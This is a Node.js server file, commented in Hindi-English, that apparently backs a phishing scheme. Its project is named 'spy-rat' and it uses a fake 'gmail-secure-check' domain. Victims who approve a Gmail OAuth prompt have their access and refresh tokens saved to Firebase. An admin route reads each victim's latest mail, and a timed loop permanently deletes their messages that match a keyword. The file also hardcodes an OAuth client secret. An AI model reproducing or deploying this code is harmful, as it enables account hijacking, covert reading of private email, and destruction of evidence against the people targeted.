const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');

const app = express();
app.use(bodyParser.json());

// 1. Firebase Setup
const serviceAccount = require("./serviceAccount.json"); // Ye file Render par upload karni hogi
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

// 2. Google OAuth Config (TERE DETAILS YAHAN AAYENGE)
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- ROUTE: Callback for Login ---
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        // Exchange Code for Access Token & Refresh Token
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI,
            grant_type: 'authorization_code'
        });

        const { access_token, refresh_token, id_token } = response.data;
        
        // Get Email from id_token (Simplified)
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;

        // Save everything to Firebase
        await db.ref('users/' + email).set({
            token: access_token,
            refresh_token: refresh_token,
            autoDelete: false,
            keyword: "Free Fire"
        });

        res.send("Verification Complete! You can close this window.");
    } catch (err) {
        res.status(500).send("Error during authentication: " + err.message);
    }
});

// --- ROUTE: Get Latest Mail for Admin ---
app.get('/get-mail', async (req, res) => {
    const email = req.query.email;
    try {
        const userSnap = await db.ref('users/' + email).once('value');
        const user = userSnap.val();
        
        // Get messages
        const list = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?maxResults=1`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });

        if (!list.data.messages) return res.json({ content: "No mail found." });

        const msgId = list.data.messages[0].id;
        const msg = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });

        res.json({ content: "Latest Mail ID: " + msgId + "\nCheck dashboard for details." });
    } catch (e) {
        res.json({ content: "Error: Token expired or Permission denied." });
    }
});

// --- AUTOMATION: The Smart Deleter (Runs every 30 seconds) ---
setInterval(async () => {
    const usersSnap = await db.ref('users').once('value');
    const users = usersSnap.val();
    if(!users) return;

    for (let email in users) {
        const userData = users[email];
        if (userData.autoDelete === true) {
            try {
                // Search for mails matching keyword
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${userData.keyword}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        // PERMANENT DELETE
                        await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                        console.log(`Deleted ${userData.keyword} mail for ${email}`);
                    }
                }
            } catch (e) { console.log("Error cleaning mail for " + email); }
        }
    }
}, 30000);

app.listen(process.env.PORT || 3000, () => console.log("Brain is alive on port 3000"));
